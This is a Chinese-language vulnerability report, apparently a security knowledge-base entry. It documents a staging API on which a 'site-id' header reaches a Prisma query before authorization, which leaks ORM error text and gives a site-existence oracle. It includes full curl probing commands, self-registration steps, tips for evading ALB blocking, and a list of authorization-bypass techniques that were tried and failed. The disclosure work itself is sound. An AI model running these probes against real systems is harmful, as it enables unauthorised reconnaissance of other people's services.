# Rubyscion/Scion staging GET /player-ops/bonus：site-id 请求头在 operator 权限判定前直入 Prisma（P2023 原文 500 + 500/400/403 站点存在性 oracle）

## 结论先行

`GET /player-ops/bonus`（staging，build 1.0.0-15608）在**任意自注册低权限玩家 Bearer** 下存在「鉴权之后、权限判定之前」的请求头解析缺陷：

| 观察 | 含义 |
|---|---|
| header `site-id` 非 UUID → 500 `code=P2023` + `Invalid \`prisma.siteConfig.findUnique()\` invocation` | header 值在 operator 权限判定前已直接作为 `where` 进 ORM |
| header `site-id` = 合法格式但不存在的 UUID → 400 `INVALID_SITE` | 查询真的执行了，存在性被区分 |
| header `site-id` = 真实 siteId → 403 `Invalid permissions` | 只有存在才继续走到权限判定 |
| 不带 `site-id` 头 → 403 `BONUS_DISABLED` | feature gate 先短路，根本不触达 site 查询 |
| 不带 `Authorization` → 401 `missing authorization header` | 鉴权在最前 |

即实际顺序：**authentication → site-id 查询 → authorization（operator 权限判定）**。三态 `500/400/403` 是**站点存在性 oracle**。

与已入库的同族路由（`POST /player-ops/purchases/{id}/recheck`、`/redemptions/{id}/recheck`、`GET /platform-ops/site/{id}`，kb 1007）的区别：**这是一条 GET、无 body、纯请求头触发**的实例，且前面多一层 `BONUS_DISABLED` feature gate 可作基线；不依赖路径参数 uuid schema。

**边界**：权限墙未被绕过，未读到任何 bonus / operator 数据。severity=low，归类 info-leak / improper-authorization-ordering。

## 一、前置条件

1. staging 玩家 Firebase 项目开放邮箱自助注册：`GET /player/session/authconfig?userType=player` 返回项目 `scion-firebase-staging-players`，`enabledProviders` 含 `email`。
2. 一个**自建** `@example.com` 测试账号（不要用真实玩家号）。取 token 三步：
   - `identitytoolkit accounts:signUp` 拿 idToken
   - `POST /player/account/register` 建号
   - `POST /player/session/open` 换 `sessionToken`
3. 请求头 `Site-Domain: player-portal.staging.<后端域>`（staging 唯一白名单值；换值会落到别的 vhost → 404/403）。
4. `curl --noproxy '*'` 直连 + 浏览器 UA + 请求间隔 ≥1s。

## 二、复现命令

```bash
API='https://api.staging.<后端域>'
SD='player-portal.staging.<后端域>'
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
TOK='<自建玩家 sessionToken>'
H=(-s -i --noproxy '*' -A "$UA" -H "Site-Domain: $SD")
AU=(-H "Authorization: Bearer $TOK")

# 0) 对照：token 与站点头有效
curl "${H[@]}" "${AU[@]}" "$API/player/account"
# 期望 200，回显本人 id / name

# 1) 基线：不带 site-id 头 → feature gate 短路，不触达 site 查询
curl "${H[@]}" "${AU[@]}" "$API/player-ops/bonus"
# → 403 {"code":"BONUS_DISABLED","message":"Bonus is disabled"}

# 2) 主判据：site-id 头在权限判定前进 Prisma，P2023 原文 500
curl "${H[@]}" "${AU[@]}" -H 'site-id: abc' "$API/player-ops/bonus"
# → 500 {"message":"\nInvalid `prisma.siteConfig.findUnique()` invocation:...
#         Inconsistent column data: Error creating UUID, invalid length:
#         expected length 32 for simple format, found 3","code":"P2023"}
# 域名形态同样触发：
curl "${H[@]}" "${AU[@]}" -H 'site-id: play.<主域>' "$API/player-ops/bonus"
# → 500 P2023 ... invalid character: expected an optional prefix of `urn:uuid:`
#         followed by [0-9a-fA-F-], found `p` at 1

# 3) 合法格式但不存在的 UUID → 400
curl "${H[@]}" "${AU[@]}" -H 'site-id: 11111111-2222-4333-8444-555555555555' "$API/player-ops/bonus"
# → 400 {"message":"That site does not exist","code":"INVALID_SITE"}

# 4) 真实 siteId → 403（进入权限判定）
curl "${H[@]}" "${AU[@]}" -H 'site-id: 1f21998c-6dbb-44c9-818a-1fd28ecc0125' "$API/player-ops/bonus"
# → 403 {"message":"Invalid permissions","code":"403"}

# 5) 顺序证明：无 Authorization 时更早失败
curl "${H[@]}" -H 'site-id: abc' "$API/player-ops/bonus"
# → 401 {"message":"missing authorization header","code":"401"}
```

## 三、判据表

| 观察 | 结论 |
|---|---|
| 无 Authorization → 401 `missing authorization header` | 鉴权在最前，端点受保护 |
| 有 Bearer、无 `site-id` 头 → 403 `BONUS_DISABLED` | feature gate 短路，**不触达** site 查询（做基线用） |
| 有 Bearer + `site-id: abc` → 500 `P2023` 含 `prisma.siteConfig.findUnique()` | **header 先于 authz 进 ORM 成立** |
| 随机合法 UUID → 400 `INVALID_SITE`；真实 siteId → 403 `Invalid permissions` | **站点存在性 oracle 成立**（500/400/403 三态） |
| 补齐合法值后仍 403 | 上限为信息泄露，不可升级 |
| 404 / 短 403 | Site-Domain 用错环境，或 UA/出口被 ALB 拦 |
| 400 `Malformed request` | `Site-Domain` 不在白名单 |

泄漏内容：Prisma 模型与调用（`prisma.siteConfig.findUnique`）、UUID 解析器内部实现与期望长度、真实 siteId 是否存在的布尔信息。

## 四、失败常见原因（按出现顺序）

1. **走了代理**：经平台 mitm 代理访问该后端常 403；必须 `--noproxy '*'`。
2. **Site-Domain 混用环境**：staging 值必须是 `player-portal.staging.<后端域>`。
3. **Firebase 未开放自助注册**：`OPERATION_NOT_ALLOWED` → 换玩家项目或放弃该前置。
4. **Authorization 用了 idToken 而非 sessionToken**：只有 `/player/session/open` 换出的 `sessionToken` 被 operator 路由识别。
5. **误把 401 当漏洞**：401 说明鉴权生效，观察点在 401 之后的三种状态。
6. **直接传合法 siteId**：只会看到 403，容易误判"没命中"；必须先用 `abc` 拿 500、再用不存在 UUID 拿 400。

## 五、价值与边界

- 可收集：Prisma 模型名、UUID 解析细节、真实 siteId 是否存在。
- 不可做：绕过 403 权限墙、读 bonus/operator 数据、切换租户。UUID 随机不可枚举，oracle 一次只能确认一个已知候选。
- 同族负面情报：kb 1004（schema-before-authz 不能绕过权限墙：伪造 operator 声明 / alg:none / 原型污染 / 路径变体全灭）、kb 1009（site-id P2023 仅为信息泄露，不要再试 X-Forwarded-For / X-Operator 等头）。
- 同族正面条目：kb 1007（recheck / platform-ops 路由三态 oracle）、kb 1054（`/player/games/ruby-games/launchURL` body→Prisma P2023）、kb 1074（`/player-ops/players/{id}/balance/update` site-id + body schema）。
